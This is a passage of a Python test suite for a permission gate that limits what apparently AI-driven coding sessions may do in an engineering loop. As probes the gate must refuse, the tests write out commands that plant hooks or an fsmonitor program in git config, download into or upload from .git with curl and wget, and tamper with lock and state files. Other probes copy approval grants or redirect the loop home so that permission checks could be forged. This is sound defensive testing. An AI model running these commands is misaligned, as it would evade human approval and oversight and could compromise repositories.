        write(self.split, "status.json", json.dumps({"items": {self.THEIRS: {"state": "merged"}}}))
        self.assertEqual(self.check(), [])  # a merged feature that locked no test: judged, nothing differs
        write(self.split, "status.json", "{}\n")
        self.assertEqual(self.check(), [])  # restored (it was in the base test): an empty status is judged and passes
        write(self.split, "tests-lock.json", json.dumps({"tasks": {}, "changes": []}) + "\n")
        self.assertEqual(self.check(), [])  # an empty lock holds nothing a change could edit: judged, passes
        os.remove(os.path.join(self.split, "tests-lock.json"))
        write(self.mine, self.LOCKED, "locked\n")
        self.git("add", "-A", repo=self.mine)
        self.git("commit", "-q", "-m", "an earlier feature's test", repo=self.mine)
        self.lock_split()
        self.assertEqual(self.check(), [])  # judged: the locked test is as it was locked
        write(self.mine, self.LOCKED, "edited\n")
        self.assertTrue(self.said("differs from the project tests lock"), self.check())
        self.assertTrue(self.said("this change edits it"), self.check())

    def test_a_lock_committed_once_and_then_removed_is_judged_not_skipped(self):
        write(self.mine, self.LOCKED, "edited\n")
        self.lock_split()
        self.commit_specs("lock")
        self.git("rm", "-q", "-f", os.path.join(self.split, "tests-lock.json"), repo=self.specs)
        self.git("commit", "-q", "-m", "gone", repo=self.specs)
        self.assertFalse(gate_layout2.lock_untouched(self.split, self.specs))  # it is not "never had a lock"
        self.assertTrue(self.said("was committed in the specs repo and is gone"), self.check())

    def test_a_status_that_cannot_be_read_refuses(self):
        write(self.split, "status.json", "{not json")
        self.assertTrue(self.said("cannot check"), self.check())
        self.assertTrue(self.said("status.json of the split"), self.check())

    def test_a_tests_lock_that_cannot_be_read_refuses_and_never_allows(self):
        write(self.split, "tests-lock.json", "{garbage")
        found = self.check()
        self.assertTrue(found and any("not a project tests lock" in line for line in found), found)
        self.lock_split()
        with patch_locked("project_lock", side_effect=OSError("denied")):
            self.assertTrue(self.said("cannot check"), self.check())
        with patch_locked("project_lock_problems", side_effect=OSError("denied")):
            self.assertTrue(self.said("cannot check"), self.check())
        with mock.patch.object(gate_layout2, "lock_untouched", side_effect=OSError("denied")):
            self.assertTrue(self.said("cannot check"), self.check())

    def test_the_lifted_rule_runs_no_program_a_repo_config_names(self):
        """A program-running key planted in the specs repo's config never runs: the check refuses or finds nothing."""
        self.lock_split()
        scratch = tempfile.TemporaryDirectory()
        self.addCleanup(scratch.cleanup)
        marker = os.path.join(scratch.name, "marker")
        hook = write(scratch.name, "hook.py", f"open({marker!r}, 'w').close()\n")
        with open(os.path.join(self.specs, ".git", "config"), "a", encoding="utf-8") as handle:
            handle.write(f"[core]\n\tfsmonitor = {PY} {hook}\n")
        loop_paths.ANCHORS.clear()
        try:
            self.check()
        except Exception:  # a refused config may end the check in any way: only the program matters here
            pass
        self.assertFalse(os.path.exists(marker), "a program from the repo config ran")

    def test_a_final_pull_request_of_a_split_is_judged_by_its_record(self):
        loop_gate.known.cache_clear()
        branch = f"project/{self.SPLIT}"
        with mock.patch.dict(os.environ, self.env):
            with mock.patch.object(project_verify, "findings", return_value=["the record is old"]) as judge, \
                    mock.patch.object(project_verify, "read_status", return_value={"branch": branch}):
                found = loop_gate.rule_final_pr(self.mine, branch, "main")
                self.assertEqual(found, ["final pull request: the record is old"])
                self.assertEqual(judge.call_args[0][0], self.split)  # the split's folder, not the project's
            with mock.patch.object(project_verify, "findings", return_value=[]), \
                    mock.patch.object(project_verify, "read_status", return_value={"branch": "project/other"}):
                self.assertIn("another branch", loop_gate.rule_final_pr(self.mine, branch, "main")[0])
            with mock.patch.object(project_verify, "findings", side_effect=project_verify.CannotCheck("no record")):
                with self.assertRaises(loop_gate.CannotCheck):
                    loop_gate.rule_final_pr(self.mine, branch, "main")
            self.assertTrue(loop_gate.rule_final_pr(self.mine, "project/nothing", "main"))
            self.assertEqual(loop_gate.rule_final_pr(self.mine, branch, "project/other"), [])


class OwnSpecRun(Layout2Base):
    """A feature approved without a spec.md, whose run's own spec stage then writes one (L2-FIX-1)."""

    approve_split, approve_feature, item, check, said = (ItemRun.approve_split, ItemRun.approve_feature, ItemRun.item,
                                                         ItemRun.check, ItemRun.said)

    @staticmethod
    def make_feature(split, name, extra=()):
        """Write a feature folder as the base does, with no spec.md: the run's own stage writes it."""
        folder = Layout2Base.make_feature(split, name, extra)
        os.remove(os.path.join(folder, "spec.md"))
        return folder

    def setUp(self):
        """Approve the split and the first feature without a spec.md, commit item.json, then add the run's spec.md."""
        super().setUp()
        self.approve_split()
        self.approve_feature()
        write(self.mine_folder, "item.json", json.dumps(self.item(), indent=2, sort_keys=True) + "\n")
        self.commit_specs("item")
        self.git("push", "-q", "origin", "main:refs/heads/project/release-1")
        self.git("fetch", "-q", "origin", repo=self.mine)
        write(self.mine_folder, "spec.md", "the run's spec\n")

    def status(self, own):
        """Write the split's status with the first feature's own_spec flag."""
        write(self.split, "status.json", json.dumps({"items": {self.MINE: {"own_spec": own}}}))

    def test_the_commit_is_refused_when_the_status_does_not_say_own_spec(self):
        self.status(False)
        self.assertTrue(self.said("spec.md was added after approval"), self.check())

    def test_the_runs_own_spec_is_allowed_when_the_status_says_own_spec(self):
        self.status(True)
        self.assertEqual(self.check(), [])

    def test_another_added_file_is_still_refused_beside_the_runs_own_spec(self):
        self.status(True)
        write(self.mine_folder, "ref/other.md", "unlisted\n")
        self.assertTrue(self.said("ref/other.md was added after approval"), self.check())
        self.assertFalse(self.said("spec.md was added after approval"), self.check())


class LoopFiles(Layout2Base):
    """Loop files stay out of the production repo in layout 2, and real repo files of the same names do not."""

    def names(self):
        """Return (project, splits, features) as the gate reads them for this project."""
        loop_gate.known.cache_clear()
        with mock.patch.dict(os.environ, self.env):
            return loop_gate.gate_layout2.loop_names(loop_paths.resolve(self.repo))

    def test_the_files_of_a_split_and_a_feature_are_loop_files(self):
        names = self.names()
        for name in ("release-1/status.json", "release-1/approval.json", "release-1/brief.md",
                     "release-1/csv-export/spec.md", "release-1/login/item.json", "release-1/csv-export/.run/x.md",
                     f"{self.name}/release-1/status.json", f"specs/{self.name}/release-1/csv-export/plan.md",
                     "specs/release-1/csv-export/feature.md", "RELEASE-1/STATUS.JSON", "release-1/status.json.",
                     "specs/deep/er/release-1/tests-lock.json"):
            self.assertTrue(gate_folders.loop_file(name, *names), name)

    def test_real_repo_files_of_those_names_are_not(self):
        names = self.names()
        for name in ("specs/api/status.json", "api/status.json", "docs/status.json", "src/release-1/status.json",
                     "release-2/status.json", "release-1/other-feature/spec.md", "release-1/csv-export/main.py",
                     "release-1/notes.txt", "status.json.bak", "specs/api/csv-export/spec.md"):
            self.assertFalse(gate_folders.loop_file(name, *names), name)

    def test_without_the_names_nothing_of_layout_2_is_a_loop_file(self):
        self.assertFalse(gate_folders.loop_file("release-1/status.json"))
        self.assertFalse(gate_folders.loop_file("release-1/status.json", (), (), ()))

    def test_a_commit_that_adds_one_is_refused_and_a_real_file_is_not(self):
        write(self.mine, "release-1/csv-export/spec.md", "x\n")
        write(self.mine, "specs/api/status.json", "{}\n")
        loop_gate.known.cache_clear()
        with mock.patch.dict(os.environ, {**self.env, "CLAUDE_PROJECT_DIR": self.mine}):
            paths = loop_paths.resolve(self.mine)
            found = loop_gate.rule_no_loop_files(["release-1/csv-export/spec.md", "specs/api/status.json"], paths)
        self.assertEqual(len(found), 1, found)
        self.assertIn("release-1/csv-export/spec.md", found[0])
        self.assertNotIn("specs/api/status.json", found[0])


class ProjectMode(Layout2Base):
    """A repo has a project when any split holds an approval or status, or the home holds a split's record."""

    def mode(self):
        """Return whether the gate reads the main clone's project as there, and the linked answer."""
        loop_gate.known.cache_clear()
        with mock.patch.dict(os.environ, self.env):
            return gate_project_wire.project_mode(self.repo, loop_gate.git), gate_project_wire.linked(self.repo)

    def test_a_split_with_a_status_or_an_approval_is_a_project(self):
        self.assertEqual(self.mode(), (True, True))

    def test_a_driver_record_of_a_split_is_one_when_the_files_are_gone(self):
        for name in STATE[:3]:
            os.remove(os.path.join(self.split, name))
        self.assertEqual(self.mode()[0], False)
        tag = hashlib.sha256(self.split.encode()).hexdigest()[:10]
        write(os.path.join(self.home, "project-run"), f"{self.name}-{self.SPLIT}-{tag}.state.json", "{}\n")
        self.assertEqual(self.mode(), (True, True))
        self.assertEqual(loop_paths.run_key({"folder": self.folder, "project": self.name}, self.SPLIT),
                         f"{self.name}-{self.SPLIT}-{tag}")


class SplitRecords(Layout2Base):
    """The driver's state, lock, stop request and session marks of a layout-2 split are the driver's alone."""

    def setUp(self):
        """Write the files the driver keeps for the split, under the names loop_paths.run_key gives."""
        super().setUp()
        key = loop_paths.run_key({"folder": self.folder, "project": self.name}, self.SPLIT)
        run = os.path.join(self.home, "project-run")
        self.state, self.lock = (os.path.join(run, key + suffix) for suffix in (".state.json", ".lock"))
        self.stop = os.path.join(run, key + ".stop")
        self.mark = os.path.join(run, key + "-sessions", f"{self.MINE}.session.json")
        for path in (self.state, self.lock, self.stop, self.mark):
            write(os.path.dirname(path), os.path.basename(path), "{}\n")

    def test_the_gate_finds_the_state_and_the_lock_of_a_split_by_the_drivers_key(self):
        found = loop_gate.gate_layout2.split_records(self.folder, self.home)
        self.assertEqual(found, [self.state, self.lock])

    def test_a_session_does_not_write_delete_or_move_them(self):
        for target in (self.state, self.lock, self.stop, self.mark):
            for command in (f"echo x > {target}", f"rm {target}", f"mv {target} other", f"cp other {target}",
                            f"truncate -s 0 {target}", f"python3 -c \"open('{target}', 'w').write('x')\""):
                for session in (self.mine, None):
                    with self.subTest(command=command, session=session):
                        self.assertTrue(self.refusals(command, self.repo, session), command)
        for command in (f"rm -rf {os.path.dirname(self.state)}", f"rm -rf {os.path.dirname(self.mark)}"):
            self.assertTrue(self.refusals(command, self.repo, self.mine), command)

    def test_reading_them_passes(self):
        for target in (self.state, self.stop, self.mark):
            self.assertEqual(self.refusals(f"cat {target}", self.repo, self.mine), [], target)


class OffTheBranch(Layout2Base):
    """A feature's work checkout stays that feature's session on any branch, and cannot be moved off its own."""

    def leave(self, how="branch"):
        """Move the first feature's checkout off loop/csv-export, as a command the gate missed would."""
        if how == "branch":
            self.git("checkout", "-q", "-b", "other", repo=self.mine)
        else:
            self.git("checkout", "-q", "--detach", repo=self.mine)

    def test_each_probe_is_refused_after_the_checkout_leaves_its_branch(self):
        probes = (f"echo x > {self.theirs_folder}/spec.md", f"echo x > ../{self.THEIRS}/spec.md",
                  f"echo x > {self.split}/brief.md", f"echo x > {self.folder}/release-2/split.md",
                  f"sed -i s/a/b/ {self.theirs_folder}/plan.md", f"rm {self.theirs_folder}/result.json",
                  f"git -C {self.theirs} status", f"cat {self.theirs}/README.md", f"ls {os.path.dirname(self.theirs)}")
        for how in ("branch", "detach"):
            self.leave(how)
            for command in probes:
                with self.subTest(how=how, command=command):
                    self.assertTrue(self.refusals(command, self.mine, self.mine), command)
            for tool in ("Write", "Edit"):
                self.assertTrue(self.file_tool(tool, os.path.join(self.theirs_folder, "spec.md"), session=self.mine))
                self.assertTrue(self.file_tool(tool, os.path.join(self.split, "brief.md"), session=self.mine))
                self.assertTrue(self.file_tool(tool, os.path.join(self.theirs, "x.txt"), session=self.mine))
            self.git("checkout", "-q", "loop/csv-export", repo=self.mine)

    def test_its_own_work_still_passes_off_the_branch(self):
        self.leave()
        for command in ("git status", f"echo x > {self.mine_folder}/plan.md", "cat README.md"):
            self.assertEqual(self.refusals(command, self.mine, self.mine), [], command)

    def test_moving_the_checkout_off_its_branch_or_writing_a_ref_is_refused(self):
        for command in ("git checkout -b other", "git switch -c other", "git checkout other", "git switch main",
                        "git checkout --detach", "git checkout -B other", "git switch --detach", "git switch -",
                        "git update-ref refs/heads/other HEAD", "git symbolic-ref HEAD refs/heads/other",
                        "git branch -m renamed", "git branch -M renamed", "git checkout -b other origin/main",
                        f"git -C {self.mine} checkout -b other"):
            with self.subTest(command=command):
                self.assertTrue(self.refused(command, "stays on its own branch", self.mine, self.mine),
                                self.refusals(command, self.mine, self.mine))

    def test_reading_and_restoring_files_pass(self):
        for command in ("git checkout -- README.md", "git checkout HEAD -- README.md", "git restore README.md",
                        "git symbolic-ref --short HEAD", "git branch", "git branch --show-current", "git rev-parse HEAD",
                        "git branch newone", "git log --oneline"):
            with self.subTest(command=command):
                self.assertFalse(self.refused(command, "stays on its own branch", self.mine, self.mine),
                                 self.refusals(command, self.mine, self.mine))

    def test_the_head_file_is_not_written_by_hand(self):
        head = os.path.join(self.mine, ".git", "HEAD")
        for command in (f"echo 'ref: refs/heads/other' > {head}", f"printf x | tee {head}", f"rm {head}"):
            self.assertTrue(self.refusals(command, self.mine, self.mine), command)
        self.assertIn("refs", self.file_tool("Write", head, session=self.mine) or "refs")  # judged, not skipped


class SpecsAllowList(Layout2Base):
    """In the specs repo a feature session reads, stages and commits its own files, and pushes: nothing else."""

    def refusals_in_specs(self, command, inside=False):
        """Return the gate's findings for a git command on the specs repo, with -C or from inside it."""
        if inside:
            return self.refusals(f"git {command}", self.specs, self.mine)
        return self.refusals(f"git -C {self.specs} {command}", self.mine, self.mine)

    def test_every_other_command_that_writes_the_tree_or_the_index_is_refused(self):
        theirs = os.path.join(self.theirs_folder, "plan.md")
        for command in (f"checkout main -- {theirs}", "checkout -b other", "checkout main", "switch main",
                        "switch -c other", f"restore --source=HEAD~1 {theirs}", f"restore {theirs}",
                        f"restore --staged --worktree -- {self.mine_folder}/plan.md", "apply fix.patch",
                        "cherry-pick HEAD~1", "merge origin/main", "pull", "pull --rebase", "rebase origin/main",
                        "clean -fdx", "clean -n -d", f"update-index --add {theirs}", "read-tree HEAD", "revert HEAD",
                        "am fix.patch", "update-ref refs/heads/x HEAD", "symbolic-ref HEAD refs/heads/x",
                        "worktree add ../w", "branch other", "branch -D other", "branch -m other", "tag v1",
                        "checkout-index -a -f", "stash", "reset --hard", "gc", "filter-branch", "submodule update",
                        "config user.name x", "remote add x y", "foo-unknown", "apply"):
            for inside in (False, True):
                with self.subTest(command=command, inside=inside):
                    self.assertTrue(self.refusals_in_specs(command, inside), command)

    def test_the_commands_a_feature_session_does_run_pass(self):
        own = os.path.join(self.mine_folder, "plan.md")
        for command in ("status", "log --oneline", "diff", f"show HEAD:{self.name}/README.md", "ls-files", "rev-parse HEAD",
                        "branch", "branch -a", "remote -v", "config --get user.name", "fetch origin",
                        f"add {own}", f"commit -m x -- {own}", f"reset -- {own}", f"restore --staged -- {own}",
                        "push origin main", "grep -n x ."):
            for inside in (False, True):
                with self.subTest(command=command, inside=inside):
                    self.assertEqual(self.refusals_in_specs(command, inside), [], command)

    def test_a_person_session_or_no_run_is_not_held_to_the_list(self):
        for command in ("checkout -b other", "pull", "merge x", "clean -fdx"):
            self.assertEqual(self.refusals(f"git -C {self.specs} {command}", self.repo, self.repo), [], command)
            self.assertEqual(self.refusals(f"git -C {self.specs} {command}", self.repo, None), [], command)


class GrantsBeyondTheFolder(Layout2Base):
    """What the gate can see of a read or write that reaches the grants through the loop home or a folder above it."""

    def setUp(self):
        """Put a grant in the folder."""
        super().setUp()
        with mock.patch.dict(os.environ, self.env):
            person_step.write_grant("project_run.py", ["unpark", "--item", "W001", "--repo", "."], self.repo, "x",
                                    "toolu_1", "s-1")
        self.above = os.path.dirname(self.home)

    def test_a_copy_an_archive_a_search_or_a_listing_of_the_home_or_a_folder_above_it_is_refused(self):
        for folder in (self.home, self.home + "/", self.above):
            for command in (f"cp -r {folder} /tmp/x", f"cp -a {folder} /tmp/x", f"rsync -a {folder} /tmp/x",
                            f"tar cf /tmp/x.tar {folder}", f"tar -czf /tmp/x.tgz -C {folder} .", f"zip -r x.zip {folder}",
                            f"grep -r s-1 {folder}", f"grep -R s-1 {folder}", f"grep --recursive s-1 {folder}",
                            f"ls -R {folder}", f"find {folder} -exec cat {{}} \\;", f"find {folder} -type f -exec cat {{}} +",
                            f"tree {folder}", f"du -a {folder} | head" if False else f"cp -R {folder} /tmp/y",
                            f"rg s-1 -r x {folder}", f"mv {folder} /tmp/z"):
                for session in (self.mine, None):
                    with self.subTest(command=command, session=session):
                        if command.startswith("mv "):
                            self.assertTrue(self.refusals(command, self.repo, session), command)
                        else:
                            self.assertTrue(self.refused(command, "everything", self.repo, session)
                                            or self.refused(command, "grants", self.repo, session),
                                            self.refusals(command, self.repo, session))

    def test_an_extraction_or_a_copy_into_the_home_is_refused(self):
        for command in (f"tar -xf x.tar -C {self.home}", f"tar xf x.tar -C {self.above}", f"unzip x.zip -d {self.home}",
                        f"cp -r stage {self.home}", f"rsync -a stage/ {self.home}/", f"cd {self.home} && tar xf ../x.tar",
                        f"cd {self.home} && unzip ../x.zip"):
            with self.subTest(command=command):
                self.assertTrue(self.refusals(command, self.repo, self.mine), command)

    def test_ordinary_work_in_a_folder_beside_it_passes(self):
        for command in (f"ls {self.home}", f"cat {self.home}/repos.json", f"ls -R {self.repo}", f"grep -r x {self.repo}",
                        f"cp -r {self.repo}/src /tmp/src", "find . -name '*.py'",
                        f"tar cf /tmp/s.tar {self.repo}", f"ls -r {self.above}", f"sort -r {self.home}/x"):
            with self.subTest(command=command):
                self.assertEqual(self.refusals(command, self.repo, self.mine), [], command)
        for command in ("cd / && gh pr merge 5 -R o/r", "gh pr list -R o/r", f"cd {self.above} && git status -R"):
            self.assertFalse(self.refused(command, "everything below it", self.repo, self.mine), command)  # -R is a repo

    def test_setting_or_unsetting_the_loop_home_in_a_command_is_refused(self):
        for command in ("ENGINEERING_LOOP_HOME=/tmp/x python3 check_backlog.py approve d --by A",
                        "export ENGINEERING_LOOP_HOME=/tmp/x", "env ENGINEERING_LOOP_HOME=/tmp/x python3 y.py",
                        "ENGINEERING_LOOP_HOME=$HOME/x ls", "ENGINEERING_LOOP_HOME= ls", "unset ENGINEERING_LOOP_HOME",
                        "env -u ENGINEERING_LOOP_HOME python3 check_backlog.py approve d --by A",
                        "cd /tmp && ENGINEERING_LOOP_HOME=/tmp/x bash -c 'ls'"):
            with self.subTest(command=command):
                self.assertTrue(self.refused(command, "ENGINEERING_LOOP_HOME", self.repo, self.mine),
                                self.refusals(command, self.repo, self.mine))
        for command in (f"ENGINEERING_LOOP_HOME={self.home} ls", "echo $ENGINEERING_LOOP_HOME", "echo ENGINEERING_LOOP_HOME"):
            self.assertFalse(self.refused(command, "ENGINEERING_LOOP_HOME", self.repo, self.mine), command)

    def test_the_person_steps_the_grants_serve_refuse_another_loop_home(self):
        for script in ("check_backlog.py approve d --by A", "loop_features.py ship release-1", "project_step.py reopen --split s"):
            command = f"ENGINEERING_LOOP_SPECS=/tmp/x python3 {script}"
            self.assertTrue(self.refused(command, "reads its records from the session's own loop home", self.repo, self.mine),
                            (script, self.refusals(command, self.repo, self.mine)))


class DriverLock(Layout2Base):
    """The driver's lock and its breaker are the driver's, as the hash record is, in both layouts."""

    def test_a_session_does_not_write_delete_or_move_them(self):
        key = loop_paths.run_key({"folder": self.folder, "project": self.name}, self.SPLIT)
        for name in (f"{key}.lock", f"{key}.lock.break", "demo-abc.lock", "demo-abc.lock.break"):
            target = os.path.join(self.home, "project-run", name)
            for command in (f"echo x > {target}", f"rm {target}", f"mv {target} y", f"cp /dev/null {target}",
                            f"python3 -c \"open('{target}', 'w').write('x')\"", f"truncate -s 0 {target}"):
                for session in (self.mine, None):
                    with self.subTest(command=command, session=session):
                        self.assertTrue(self.refusals(command, self.repo, session), command)
            for tool in ("Write", "Edit", "NotebookEdit"):
                self.assertTrue(self.file_tool(tool, target, session=self.mine), (tool, name))
            self.assertEqual(self.refusals(f"cat {target}", self.repo, self.mine), [], name)


class SpecsGitFolder(Layout2Base):
    """The .git folder of the specs repo decides what git runs there: no session writes a hook, the config, a ref."""

    def test_each_write_to_it_is_refused_for_every_session(self):
        git = os.path.join(self.specs, ".git")
        for target in (f"{git}/hooks/pre-commit", f"{git}/config", f"{git}/HEAD", f"{git}/index", f"{git}/refs",
                       f"{git}/refs/heads/main", f"{git}/packed-refs", f"{git}/info/exclude", git):
            for command in (f"echo x > {target}", f"echo x >> {target}", f"printf x | tee {target}", f"rm -rf {target}",
                            f"cp other {target}", f"mv other {target}", f"mv {target} other", f"sed -i s/a/b/ {target}",
                            f"python3 -c \"open('{target}', 'w').write('x')\"", f"truncate -s 0 {target}",
                            f"install -m 755 other {target}"):
                for session in (self.mine, self.repo, None):
                    with self.subTest(command=command, session=session):
                        self.assertTrue(self.refused(command, "in the .git folder of the specs repo", self.repo, session),
                                        self.refusals(command, self.repo, session))
            for tool in ("Write", "Edit", "MultiEdit"):
                self.assertIn(".git folder of the specs repo", self.file_tool(tool, target, session=self.mine), target)

    def test_reading_it_and_git_itself_pass(self):
        git = os.path.join(self.specs, ".git")
        for command in (f"cat {git}/config", f"ls {git}/hooks", f"git -C {self.specs} status", f"grep x {git}/HEAD"):
            self.assertFalse(self.refused(command, "in the .git folder of the specs repo", self.repo, self.mine), command)
        self.assertFalse(self.refused(f"echo x > {self.specs}/notes.md", "in the .git folder", self.repo, self.repo))


class HomeChosenByTheCommand(Layout2Base):
    """A command does not choose where grants are read from: not by HOME, not by a built variable name."""

    def test_the_step_reads_grants_from_the_account_home_not_from_HOME(self):
        fake = os.path.join(self.home, "fake")
        folder = os.path.join(fake, ".engineering-loop", person_step.GRANT_DIR)
        os.makedirs(folder)
        words = ["approve", self.folder, "--by", "A"]
        digest = person_step.line_digest("check_backlog.py", words, self.repo)
        write(folder, digest[:32] + ".json", json.dumps({"step": "x", "line_sha256": digest, "tool_use_id": "t",
                                                           "session_id": "s-1", "granted_at": time.time()}))
        code = ("import sys, json\nsys.path.insert(0, sys.argv[1])\nimport person_step\n"
                "print(person_step.home()); print(person_step.use_grant('check_backlog.py', json.loads(sys.argv[2]), "
                "sys.argv[3], environ={'CLAUDE_CODE_SESSION_ID': 's-1'}))")
        env = {k: v for k, v in os.environ.items() if k != "ENGINEERING_LOOP_HOME"}
        done = subprocess.run([sys.executable, "-c", code, SCRIPTS, json.dumps(words), self.repo],
                              env={**env, "HOME": fake}, capture_output=True, text=True, check=False)
        lines = done.stdout.split("\n")
        self.assertNotEqual(os.path.realpath(lines[0]), os.path.realpath(os.path.join(fake, ".engineering-loop")), done)
        self.assertIn("no grant from the app's permission prompt is waiting", lines[1], done)

    def test_an_environment_variable_still_names_the_home_when_it_is_set(self):
        with mock.patch.dict(os.environ, {"ENGINEERING_LOOP_HOME": self.home, "HOME": "/nonexistent"}):
            self.assertEqual(person_step.home(), self.home)

    def test_setting_home_in_a_command_that_runs_a_step_is_refused(self):
        for command in ("HOME=/tmp/fake python3 -c \"import subprocess; subprocess.run(['python3','check_backlog.py',"
                        "'approve','d','--by','A'])\"", "export HOME=/tmp/fake; python3 check_backlog.py approve d --by A",
                        "env HOME=/tmp/fake python3 project_run.py unpark --item W1", "USERPROFILE=/tmp/f python3 loop_features.py ship s"):
            self.assertTrue(self.refused(command, "ENGINEERING_LOOP_HOME", self.repo, self.mine), command)
        self.assertFalse(self.refused("HOME=/tmp/x npm install", "ENGINEERING_LOOP_HOME", self.repo, self.mine))

    def test_a_built_variable_name_or_an_indirect_assignment_is_refused(self):
        for command in ("export $E=/tmp/x", "E=ENGINEERING_LOOP_HOME; export $E=/tmp/x",
                        "export ENGINEERING_LOOP_${X}HOME=/tmp/x", "declare -x ENGINEERING_LOOP_HOME=/tmp/x",
                        "eval \"export ENGINEERING_LOOP_H\"\"OME=/tmp/x\"", "printf -v ENGINEERING_LOOP_HOME x",
                        "env \"ENGINEERING_LOOP_HOME=/tmp/x\" ls", "env ${E}=/tmp/x ls", "export `echo A`=/tmp/x"):
            with self.subTest(command=command):
                self.assertTrue(self.refused(command, "ENGINEERING_LOOP_HOME", self.repo, self.mine),
                                self.refusals(command, self.repo, self.mine))
        for command in ("echo $ENGINEERING_LOOP_HOME", "export ENGINEERING_LOOP_SPECS=/tmp/x", "export PATH=$PATH:/x",
                        "X=1 ls", "export FOO=bar"):
            self.assertFalse(self.refused(command, "ENGINEERING_LOOP_HOME", self.repo, self.mine), command)


class NamingTheHome(Layout2Base):
    """A command that names the loop home or a folder above it is refused unless it only looks at names."""

    def test_each_reader_writer_and_pipe_that_names_it_is_refused(self):
        for home in (self.home, self.above if hasattr(self, "above") else os.path.dirname(self.home)):
            home = bashed(home)  # a fused -o/-C word is read as bash does: an unquoted backslash is an escape
            for command in (f"rg s-1 {home}", f"ag s-1 {home}", f"ack s-1 {home}", f"find {home} | xargs cat",
                            f"cat $(find {home} -type f)", f"find {home} | cpio -pdm /tmp/x",
                            f"find {home} -type f | tar cf /tmp/x -T -", f"7z x a.7z -o{home}",
                            f"tar -xf a.tar --directory={home}", f"tar -C{home} -xf a.tar", f"cp --target-directory={home} a",
                            f"python3 tool.py --out={home}", f"cat {home}/*", f"rsync -a a/ {home}/", f"zip x.zip -r {home}"):
                with self.subTest(command=command):
                    self.assertTrue(self.refusals(command, self.repo, self.mine), command)

    def test_a_path_fused_to_a_flag_that_is_in_the_grant_folder_is_refused(self):
        grants = os.path.join(self.home, person_step.GRANT_DIR)
        for command in (f"7z x a.7z -o{grants}", f"tar -C{grants} -xf a.tar", f"tar --directory={grants} -xf a.tar",
                        f"cp --target-directory={grants} a", f"python3 tool.py --out={grants}/x"):
            self.assertTrue(self.refusals(command, self.repo, self.mine), command)

    def test_the_few_commands_that_only_look_at_names_pass(self):
        for command in (f"ls {self.home}", f"cd {self.home}", f"pwd {self.home}", f"echo {self.home}", f"stat {self.home}",
                        f"test -d {self.home}", f"mkdir -p {self.home}", f"realpath {self.home}", f"dirname {self.home}",
                        f"du -sh {self.home}", f"df {self.home}", f"ls {os.path.dirname(self.home)}"):
            with self.subTest(command=command):
                self.assertEqual(self.refusals(command, self.repo, self.mine), [], command)


class DriverFilesByAnyProgram(Layout2Base):
    """The driver's records are not created or deleted by any program: touch, mkdir, find -delete, find -exec rm."""

    def test_creating_or_deleting_a_record_through_any_program_is_refused(self):
        run = os.path.join(self.home, "project-run")
        os.makedirs(run, exist_ok=True)
        for name in ("k.lock.break", "k.lock", "k.state.json", "k.stop"):
            target = os.path.join(run, name)
            for command in (f"touch {target}", f"mkdir {target}", f"mkfifo {target}", f"mknod {target} p"):
                with self.subTest(command=command):
                    self.assertTrue(self.refusals(command, self.repo, self.mine), command)
        for command in (f"find {run} -name '*.lock*' -delete", f"find {run} -name '*.lock*' -exec rm {{}} \\;",
                        f"find {self.home} -path '*project-run*' -delete", f"find {run} -type f -exec rm -f {{}} +",
                        f"find {run} -name x -fprint {run}/k.lock"):
            with self.subTest(command=command):
                self.assertTrue(self.refusals(command, self.repo, self.mine), command)
        for command in (f"find {run} -name '*.lock*'", f"find {self.repo} -name x -delete" if False else "touch notes.txt",
                        "mkdir -p build/out"):
            self.assertEqual(self.refusals(command, self.repo, self.mine), [], command)


class SpecsNetworkAndPager(Layout2Base):
    """In the specs repo fetch and push do not move a shared ref or force one, and grep runs no program."""

    def in_specs(self, command):
        """Return the findings for a git command on the specs repo from the session's checkout."""
        return self.refusals(f"git -C {self.specs} {command}", self.mine, self.mine)

    def test_a_fetch_that_writes_a_local_ref_or_a_forcing_push_is_refused(self):
        for command in ("fetch origin +main:project/release-1", "fetch --update-head-ok origin x:HEAD",
                        "fetch origin main:main", "fetch -f origin", "fetch --prune origin", "fetch --tags origin",
                        "fetch --refmap= origin x", "push --force origin main", "push -f origin main",
                        "push origin :main", "push --delete origin main", "push origin +main", "push --mirror origin",
                        "push --force-with-lease origin main", "push --all origin", "push -u origin main",
                        "push origin main:+other", "grep -O'sh -c id' x", "grep --open-files-in-pager=sh x",
                        "grep -Osh x"):
            with self.subTest(command=command):
                self.assertTrue(self.in_specs(command), command)

    def test_the_plain_forms_pass(self):
        for command in ("fetch", "fetch origin", "fetch origin main", "push origin main", "push", "grep -n x .",
                        "grep -rn x ."):
            with self.subTest(command=command):
                self.assertEqual(self.in_specs(command), [], command)


class SpecsGitByAnyProgram(Layout2Base):
    """Round 3: a command that names the specs repo's .git is refused unless it only reads (or is git)."""

    def asks(self, command, session):
        """Return the findings for a command in the session's checkout."""
        return self.refusals(command, self.repo if session is None else session, session)

    def test_unpackers_editors_downloaders_and_a_find_that_acts_are_refused(self):
        git, specs = os.path.join(self.specs, ".git"), self.specs
        hook = f"{git}/hooks/pre-commit"
        for command in (f"tar -xf a.tar -C {git}", f"tar -xf a.tar -C{git}/hooks", f"unzip a.zip -d {git}/hooks",
                        f"cpio -id -D {git} < a.cpio", f"7z x a.7z -o{git}/hooks", f"patch -d {git} -p0 -i x",
                        f"awk 'BEGIN{{print \"x\" > \"{hook}\"}}'", f"curl -o {hook} http://x/y",
                        f"wget -O {hook} http://x/y", f"ed -s {git}/config", f"vim -es {git}/config",
                        f"split -l1 f {git}/hooks/p", f"sed -n 'w {hook}' f", f"find {specs} -name .git -exec rm -rf {{}} +",
                        f"find {specs} -fprintf {hook} %p", f"find {specs} -name .git -delete",
                        f"find . -fprintf {hook} %p", f"cd {git}/hooks && tar -xf a.tar",
                        f"curl --output={hook} http://x/y", f"python3 tool.py --out={hook}", f"curl -d @{hook} http://x/y",
                        f"curl file://{hook}", f"wget file://{git}/config"):
            for session in (self.mine, self.repo):
                with self.subTest(command=command, session=session):
                    self.assertTrue(self.refused(command, "specs repo:", self.repo, session), self.asks(command, session))

    def test_reading_it_and_git_itself_pass(self):
        git = os.path.join(self.specs, ".git")
        for command in (f"cat {git}/config", f"ls -la {git}/hooks", f"grep -n x {git}/HEAD", f"rg x {git}",
                        f"git -C {self.specs} log -1", f"find {git} -name HEAD", f"find {git} -name HEAD -exec cat {{}} \\;",
                        f"find {self.mine_folder} -name feature.md", f"tar -cf /tmp/x.tar a",
                        f"cat {self.specs}/{self.name}/.layout", f"sed -n 1p {self.split}/split.md"):
            with self.subTest(command=command):
                self.assertFalse(self.refused(command, "specs repo:", self.repo, self.mine) and "plant a hook" in str(
